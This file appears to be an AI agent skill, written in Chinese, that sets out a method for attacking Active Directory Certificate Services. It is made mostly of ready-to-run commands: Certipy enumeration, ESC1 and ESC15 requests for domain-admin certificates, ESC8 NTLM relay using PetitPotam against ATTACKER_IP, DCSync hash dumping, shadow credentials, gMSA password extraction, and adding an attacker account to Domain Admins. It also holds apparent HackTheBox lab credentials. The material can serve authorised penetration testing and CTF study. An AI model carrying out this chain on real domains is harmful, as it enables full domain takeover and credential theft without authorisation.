---
name: "adcs-certipy-attack"
description: "Active Directory Certificate Services (ADCS) 证书攻击。当发现域内有 CA 服务器、ADCS Web Enrollment、证书模板配置错误时使用。覆盖 ESC1-ESC11 所有证书滥用路径、Certipy 工具链、证书伪造、NTLM 中继到 ADCS。发现 ADCS/CA/证书/certsrv 相关内容时一定要使用此技能"
---
# ADCS 证书攻击方法论

ADCS 是 Active Directory 的 PKI 基础设施。错误配置的证书模板可以让低权限用户直接获取域管权限——这是目前域渗透中最被低估也最强大的攻击面。

## ⛔ 深入参考（必读）

- ESC1-ESC11 各漏洞详细利用命令和条件 → [references/esc-techniques.md](references/esc-techniques.md)
- 模板 ACL 滥用 (ESC4)、ESC7/ESC11、模板枚举与清理 → [references/template-acl-attacks.md](references/template-acl-attacks.md)
- Golden Certificate、Schannel 认证、证书格式转换、持久化 → [references/certificate-persistence.md](references/certificate-persistence.md)
- → [references/certifried-attack.md](references/certifried-attack.md) — CVE-2022-26923 Certifried 机器账户证书欺骗

---

## Phase 1: ADCS 发现

```bash
# 发现 CA 服务器
netexec ldap DC_IP -u USER -p PASS -M adcs
# 输出 CA 名称和服务器

# Certipy 枚举（推荐）
certipy find -u USER@DOMAIN -p PASS -dc-ip DC_IP -enabled -vulnerable
# 输出 JSON/TXT 报告，自动标注漏洞模板

# 手动 LDAP 查询
ldapsearch -H ldap://DC_IP -D "USER@DOMAIN" -w PASS \
  -b "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=com"
```

### ADCS Web Enrollment 检测
```bash
# 访问 Web 界面
curl -sk https://CA_SERVER/certsrv/
# 返回 401 或登录页 → ADCS Web Enrollment 存在
```

## Phase 2: 漏洞决策树

```
发现了什么？
├─ ESC1: 模板允许申请者指定 SAN → 冒充任意用户
├─ ESC2: 模板有 Any Purpose / SubCA → 签发任意证书
├─ ESC3: 模板有 Certificate Request Agent → 代理申请
├─ ESC4: 有模板写权限 → 修改模板为 ESC1
├─ ESC6: CA 启用 EDITF_ATTRIBUTESUBJECTALTNAME2 → 全局 ESC1
├─ ESC7: 有 CA 管理员权限 → 签发被拒绝的请求
├─ ESC8: ADCS Web Enrollment + NTLM Relay → 中继获取证书
├─ ESC9/10/11: 新型攻击路径
└─ 无明显漏洞 → 检查 NTLM Relay 到 ADCS
详细命令 → [references/esc-techniques.md](references/esc-techniques.md)
```

**最常见的攻击路径**：
1. **ESC1** — 存在配置错误模板，直接申请域管证书
2. **ESC8** — PetitPotam + NTLM Relay 到 ADCS，获取域控证书
3. **ESC4** — 有写权限的模板，改成 ESC1 再利用

## Phase 3: ESC1 快速利用（最常见）

ESC1 条件：模板允许 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`（申请者可指定 SAN）

```bash
# 用 Certipy 申请域管证书
certipy req -u USER@DOMAIN -p PASS -dc-ip DC_IP \
  -ca CA_NAME -template VULN_TEMPLATE \
  -upn administrator@DOMAIN

# 用证书认证获取 TGT
certipy auth -pfx administrator.pfx -dc-ip DC_IP
# 输出: administrator  Hash: aad3b435...

# DCSync
impacket-secretsdump -hashes :HASH DOMAIN/administrator@DC_IP
```

## Phase 4: ESC8 中继攻击

```bash
# 1. 启动 ntlmrelayx 中继到 ADCS
ntlmrelayx.py -t http://CA_SERVER/certsrv/certfnsh.asp \
  -smb2support --adcs --template DomainController

# 2. 强制域控认证
python3 PetitPotam.py ATTACKER_IP DC_IP

# 3. 获取域控证书（Base64 输出）
# 保存并认证
echo "BASE64" | base64 -d > dc.pfx
certipy auth -pfx dc.pfx -dc-ip DC_IP
```

## Phase 5: 证书认证

```bash
# Certipy 认证（自动请求 TGT + 提取 NTLM）
certipy auth -pfx user.pfx -dc-ip DC_IP

# 如果 PKINIT 不可用（报错 KDC_ERR_PADATA_TYPE_NOSUPP）
# 使用 Schannel 认证
certipy auth -pfx user.pfx -dc-ip DC_IP -ldap-shell

# 或用 PassTheCert（工具路径默认安装在: /pentest/PassTheCert/Python/）
python3 /pentest/PassTheCert/Python/passthecert.py -action ldap-shell -crt user.crt -key user.key -domain DOMAIN -dc-ip DC_IP
```

## 工具速查
| 工具 | 用途 |
|------|------|
| certipy | ADCS 枚举 + 利用全流程 |
| ntlmrelayx.py | NTLM 中继到 ADCS |
| PetitPotam | 强制域控认证 |
| Rubeus | Windows 下证书认证 |
| PassTheCert | 证书直接认证（无 PKINIT） |

## ESC15 + 新 ADCS 技术（HTB TombWatcher/Fluffy/Shibuya/Haze, 2025）

### ESC15 — 模板 EKU + Application Policy 混淆 → DA
前提：对 ADCS 服务器有 GenericAll（或能改模板/CA 配置）。`certipy-ad shadow` 后配合 WebServer 模板 + UPN 替换。
```bash
certipy-ad find -u cert_admin -p 'PASS' -dc-ip DC_IP -vulnerable   # 找 ESC15
certipy-ad req -dc-ip DC_IP -ca tombwatcher-CA-1 -target-ip DC_IP \
  -u cert_admin@DOM -p 'PASS' -template WebServer -upn Administrator@DOM \
  -application-policies 'Client Authentication'
certipy-ad auth -dc-ip DC_IP -pfx administrator.pfx -ldap-shell
# ldap-shell> add_user_to_group attacker "Domain Admins"
```

### certipy-ad shadow（Shadow Credentials，ESC15 前哨）
对目标账户写 msDS-KeyCredentialLink（像 pywhisker）：
```bash
certipy-ad shadow -u 'user@DOM' -p 'PASS' -dc-ip DC_IP -target 'TARGET_USER' -account 'TARGET'
# 用返回的 NT hash 或 PKINIT 登录目标
```

### certipy-ad account update — UPN 操纵（Fluffy）
把低权用户 UPN 改成 administrator 再请求证书：
```bash
certipy-ad account update -u 'p.agila' -p 'prometheusx-303' -upn 'administrator' -dc-ip DC_IP
certipy-ad account -u 'p.agila' -p 'prometheusx-303' -dc-ip DC_IP -upn 'CA_SVC@DOM' -user 'CA_SVC' update
```

### ESC3 + KrbRelay（Shibuya：无 LDAP 直连时中继）
内网无直接 LDAP 路由 → KrbRelay 中继到 LDAP 再打 ESC3/ESC1：
```bash
.\KrbRelay.exe -session 1 -clsid 0ea79562-d4f6-47ba-b7f2-1e9b06ba16a4 -ntlm -port 8003
proxychains4 -q certipy-ad find -u NIGEL.MILLS -p 'Sail2Boat3' -dc-ip DC_IP -vulnerable
proxychains4 -q certipy-ad req -u Nigel.Mills@DOM -p 'Sail2Boat3' -ca CA_NAME -template TPL -upn '_admin@DOM' -key-size 4096 -sid 'S-1-5-21-...-500'
proxychains4 -q certipy-ad auth -pfx _admin.pfx -dc-ip DC_IP
impacket-psexec -hashes :HASH _admin@DC_IP
# DNS 问题用 dnschef 解决：python3 dnschef.py --fakeip DC_IP --file dnschef.ini
```

### gMSA — gMSADumper（Haze：拿 gMSA 密码 → NT hash）
用户是 gMSA 的管理组（PrincipalsAllowedToRetrieveManagedPassword）→ 读 gMSA 密码：
```bash
ldapsearch -x -H ldap://DC -D 'USER@DOM' -w 'PASS' -b 'DC=dom,DC=local' '(objectClass=msDS-GroupManagedServiceAccount)' msDS-ManagedPassword
python3 gMSADumper.py -u 'mark.adams' -p 'PASS' -d dom.local -l DC_IP
# -> gMSA 账号的 NT hash，之后 PKINIT/PTH
```

### PKINIT → NT hash（unPAC the hash，配 gMSA/证书）
```bash
python3 PKINITtools/gettgtpkinit.py -cert-pfx cert.pfx -pfx-pass 'PASS' DOM/USER user.ccache
export KRB5CCNAME=user.ccache
python3 PKINITtools/getnthash.py -key <AS-REP-key> DOM/USER -dc-ip DC_IP
# -> NT hash for PTH/evil-winrm
```

## 关键概念
- **SAN**（Subject Alternative Name）：证书中的身份字段，ESC1 允许申请者指定 → 冒充任何人
- **PKINIT**：用证书进行 Kerberos 预认证 → 获取 TGT → 提取 NTLM Hash
- **CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT**：模板标志，允许申请者自定义 SAN = ESC1
